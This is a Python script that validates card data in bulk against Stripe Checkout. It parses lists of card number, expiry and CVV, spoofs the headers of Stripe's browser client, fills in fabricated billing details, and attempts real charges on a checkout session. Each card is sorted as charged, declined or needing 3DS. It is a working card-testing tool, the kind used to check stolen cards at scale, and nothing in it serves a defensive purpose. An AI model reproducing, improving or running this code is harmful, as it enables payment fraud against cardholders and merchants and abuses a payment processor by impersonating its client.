import re
import aiohttp
import time

HEADERS = {
    "accept": "application/json",
    "content-type": "application/x-www-form-urlencoded",
    "origin": "https://checkout.stripe.com",
    "referer": "https://checkout.stripe.com/",
    "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "stripe-version": "2020-08-27",
    "x-stripe-client-user-agent": '{"bindings_version":"5.26.0","lang":"JavaScript","lang_version":"Chrome 120","platform":"Web","publisher":"stripe","uname":"","stripe_js_id":"stripe-js-v3"}'
}

_session = None

async def get_session():
    global _session
    if _session is None or _session.closed:
        _session = aiohttp.ClientSession(
            connector=aiohttp.TCPConnector(limit=100, ttl_dns_cache=300),
            timeout=aiohttp.ClientTimeout(total=25, connect=8)
        )
    return _session

def parse_card(text: str) -> dict:
    text = text.strip()
    parts = re.split(r'[|:/\\\-\s]+', text)
    if len(parts) < 4:
        return None
    cc = re.sub(r'\D', '', parts[0])
    if not (15 <= len(cc) <= 19):
        return None
    month = parts[1].strip()
    if len(month) == 1:
        month = f"0{month}"
    if not (len(month) == 2 and month.isdigit() and 1 <= int(month) <= 12):
        return None
    year = parts[2].strip()
    if len(year) == 4:
        year = year[2:]
    if len(year) != 2:
        return None
    cvv = re.sub(r'\D', '', parts[3])
    if not (3 <= len(cvv) <= 4):
        return None
    return {"cc": cc, "month": month, "year": year, "cvv": cvv}

def parse_cards(text: str) -> list:
    cards = []
    for line in text.strip().split('\n'):
        line = line.strip()
        if line:
            card = parse_card(line)
            if card:
                cards.append(card)
    return cards

async def init_checkout(pk: str, cs: str) -> dict:
    s = await get_session()
    body = f"key={pk}&eid=NA&browser_locale=en-US&redirect_type=url"
    async with s.post(f"https://api.stripe.com/v1/payment_pages/{cs}/init", headers=HEADERS, data=body) as r:
        return await r.json()

async def charge_card_fast(card: dict, pk: str, cs: str, init_data: dict) -> dict:
    start = time.perf_counter()
    result = {"card": f"{card['cc']}|{card['month']}|{card['year']}|{card['cvv']}", "status": None, "response": None, "time": 0}
    
    try:
        s = await get_session()
        
        email = init_data.get("customer_email") or "john@example.com"
        checksum = init_data.get("init_checksum", "")
        
        lig = init_data.get("line_item_group")
        inv = init_data.get("invoice")
        if lig:
            total, subtotal = lig.get("total", 0), lig.get("subtotal", 0)
        elif inv:
            total, subtotal = inv.get("total", 0), inv.get("subtotal", 0)
        else:
            pi = init_data.get("payment_intent") or {}
            total = subtotal = pi.get("amount", 0)
        
        cust = init_data.get("customer") or {}
        addr = cust.get("address") or {}
        name = cust.get("name") or "John Smith"
        country = addr.get("country") or "US"
        line1 = addr.get("line1") or "476 West White Mountain Blvd"
        city = addr.get("city") or "Pinetop"
        state = addr.get("state") or "AZ"
        zip_code = addr.get("postal_code") or "85929"
        
        pm_body = (
            f"type=card"
            f"&card[number]={card['cc']}"
            f"&card[cvc]={card['cvv']}"
            f"&card[exp_month]={card['month']}"
            f"&card[exp_year]={card['year']}"
            f"&billing_details[name]={name}"
            f"&billing_details[email]={email}"
            f"&billing_details[address][country]={country}"
            f"&billing_details[address][line1]={line1}"
            f"&billing_details[address][city]={city}"
            f"&billing_details[address][postal_code]={zip_code}"
            f"&billing_details[address][state]={state}"
            f"&payment_user_agent=stripe.js%2Facacia+card%2Fcheckout"
            f"&referrer=https%3A%2F%2Fcheckout.stripe.com"
            f"&key={pk}"
        )
        
        async with s.post("https://api.stripe.com/v1/payment_methods", headers=HEADERS, data=pm_body) as r:
            pm = await r.json()
        
        if "error" in pm:
            result["status"] = "DECLINED"
            result["response"] = pm["error"].get("message", "Card error")
            result["time"] = round(time.perf_counter() - start, 2)
            return result
        
        pm_id = pm.get("id")
        if not pm_id:
            result["status"] = "FAILED"
            result["response"] = "No PM"
            result["time"] = round(time.perf_counter() - start, 2)
            return result
        
        conf_body = f"eid=NA&payment_method={pm_id}&expected_amount={total}&last_displayed_line_item_group_details[subtotal]={subtotal}&last_displayed_line_item_group_details[total_exclusive_tax]=0&last_displayed_line_item_group_details[total_inclusive_tax]=0&last_displayed_line_item_group_details[total_discount_amount]=0&last_displayed_line_item_group_details[shipping_rate_amount]=0&expected_payment_method_type=card&key={pk}&init_checksum={checksum}"
        
        async with s.post(f"https://api.stripe.com/v1/payment_pages/{cs}/confirm", headers=HEADERS, data=conf_body) as r:
            conf = await r.json()
        
        if "error" in conf:
            err = conf["error"]
            dc = err.get("decline_code", "")
            msg = err.get("message", "Failed")
            result["status"] = "DECLINED"
            result["response"] = f"{dc.upper()}: {msg}" if dc else msg
        else:
            pi = conf.get("payment_intent") or {}
            st = pi.get("status", "") or conf.get("status", "")
            if st == "succeeded":
                result["status"] = "CHARGED"
                result["response"] = "Charged"
            elif st == "requires_action":
                result["status"] = "3DS"
                result["response"] = "3DS Required"
            elif st == "requires_payment_method":
                result["status"] = "DECLINED"
                result["response"] = "Declined"
            else:
                result["status"] = "UNKNOWN"
                result["response"] = st or "Unknown"
                
    except Exception as e:
        result["status"] = "ERROR"
        result["response"] = str(e)[:40]
    
    result["time"] = round(time.perf_counter() - start, 2)
    return result

async def charge_card(card: dict, checkout_data: dict) -> dict:
    pk, cs = checkout_data.get("pk"), checkout_data.get("cs")
    if not pk or not cs:
        return {"card": f"{card['cc']}|{card['month']}|{card['year']}|{card['cvv']}", "status": "FAILED", "response": "No PK/CS", "time": 0}
    init_data = await init_checkout(pk, cs)
    if "error" in init_data:
        return {"card": f"{card['cc']}|{card['month']}|{card['year']}|{card['cvv']}", "status": "FAILED", "response": init_data["error"].get("message", "Init failed"), "time": 0}
    return await charge_card_fast(card, pk, cs, init_data)
